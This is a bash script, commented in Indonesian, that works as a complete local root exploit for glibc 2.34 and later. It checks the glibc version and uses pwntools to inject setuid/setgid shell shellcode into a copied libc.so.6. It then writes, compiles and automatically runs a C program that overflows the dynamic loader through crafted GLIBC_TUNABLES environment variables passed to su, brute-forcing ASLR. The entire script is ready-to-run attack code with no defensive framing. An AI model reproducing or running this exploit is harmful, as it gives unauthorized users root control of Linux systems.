#!/bin/bash

# ANSI colors minimalis
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
RESET='\033[0m'

# Deteksi versi glibc
glibc_version=$(ldd --version | head -n 1 | awk '{print $NF}')

# Cek apakah rentan (>= 2.34)
if [[ $(echo "$glibc_version 2.34" | awk '{print ($1 >= $2)}') -ne 0 ]]; then
    echo -e "${RED}[!] Vulnerable: glibc $glibc_version detected.${RESET}"
    
    # 1. Modifikasi libc via Python (Silent)
    echo -e "${YELLOW}[>] Preparing forged libc...${RESET}"
    python3 - << EOF 2>/dev/null
from pwn import *
import os
context.os = "linux"
context.arch = "x86_64"
try:
    libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
    d = bytearray(open(libc.path, "rb").read())
    sc = asm(shellcraft.setuid(0) + shellcraft.setgid(0) + shellcraft.sh())
    orig = libc.read(libc.sym["__libc_start_main"], 0x10)
    idx = d.find(orig)
    d[idx : idx + len(sc)] = sc
    open("./libc.so.6", "wb").write(d)
except:
    pass
EOF

    # 2. Generate exp.c (Silent)
    cat > exp.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <time.h>
#include <sys/stat.h>
#include <sys/resource.h>
#include <sys/wait.h>

#define FILL_SIZE 0xd00
#define BOF_SIZE 0x600

int64_t time_us() {
    struct timespec tms;
    if (clock_gettime(CLOCK_REALTIME, &tms)) return -1;
    int64_t micros = tms.tv_sec * 1000000;
    micros += tms.tv_nsec / 1000;
    if (tms.tv_nsec % 1000 >= 500) ++micros;
    return micros;
}

int main(void) {
    char filler[FILL_SIZE], kv[BOF_SIZE], filler2[BOF_SIZE + 0x20], dt_rpath[0x20000];
    char *argv[] = {"/usr/bin/su", "--help", NULL};
    char *envp[0x1000] = {NULL};

    if (mkdir("\"", 0755) == 0) {
        int sfd, dfd, len;
        char buf[0x1000];
        dfd = open("\"/libc.so.6", O_CREAT | O_WRONLY, 0755);
        sfd = open("./libc.so.6", O_RDONLY);
        while ((len = read(sfd, buf, sizeof(buf))) > 0) write(dfd, buf, len);
        close(sfd); close(dfd);
    }

    memset(filler, 'F', sizeof(filler));
    memcpy(filler, "GLIBC_TUNABLES=glibc.malloc.mxfast=", 35);
    filler[sizeof(filler)-1] = '\0';

    memset(kv, 'A', sizeof(kv));
    memcpy(kv, "GLIBC_TUNABLES=glibc.malloc.mxfast=glibc.malloc.mxfast=", 54);
    kv[sizeof(kv)-1] = '\0';

    memset(filler2, 'F', sizeof(filler2));
    memcpy(filler2, "GLIBC_TUNABLES=glibc.malloc.mxfast=", 35);
    filler2[sizeof(filler2)-1] = '\0';

    for (int i = 0; i < 0xfff; i++) envp[i] = "";

    for (int i = 0; i < sizeof(dt_rpath); i += 8) *(uintptr_t *)(dt_rpath + i) = -0x14ULL;
    dt_rpath[sizeof(dt_rpath) - 1] = '\0';

    envp[0] = filler;
    envp[1] = kv;
    envp[0x65 + 0xb8] = "\x30\xf0\xff\xff\xfd\x7f";
    envp[0xf7f] = filler2;
    for (int i = 0; i < 0x2f; i++) envp[0xf80 + i] = dt_rpath;
    envp[0xffe] = "AAAA";

    struct rlimit rlim = {RLIM_INFINITY, RLIM_INFINITY};
    setrlimit(RLIMIT_STACK, &rlim);

    int pid;
    for (int ct = 1;; ct++) {
        if (ct % 500 == 0) printf("[*] Attempt %d...\n", ct);
        if ((pid = fork()) < 0) break;
        if (pid == 0) {
            execve(argv[0], argv, envp);
            _exit(1);
        } else {
            int wstatus;
            int64_t st = time_us();
            wait(&wstatus);
            if (!WIFSIGNALED(wstatus) && (time_us() - st > 1000000)) break;
        }
    }
    return 0;
}
EOF

    # 3. Kompilasi & Eksekusi Otomatis
    gcc -o exp exp.c 2>/dev/null
    if [[ $? -eq 0 ]]; then
        echo -e "${GREEN}[+] Compile success. Bruteforcing ASLR (be patient)...${RESET}"
        ./exp
    else
        echo -e "${RED}[-][Error] Compiler failed.${RESET}"
    fi
else
    echo -e "${GREEN}[+] System not vulnerable.${RESET}"
fi
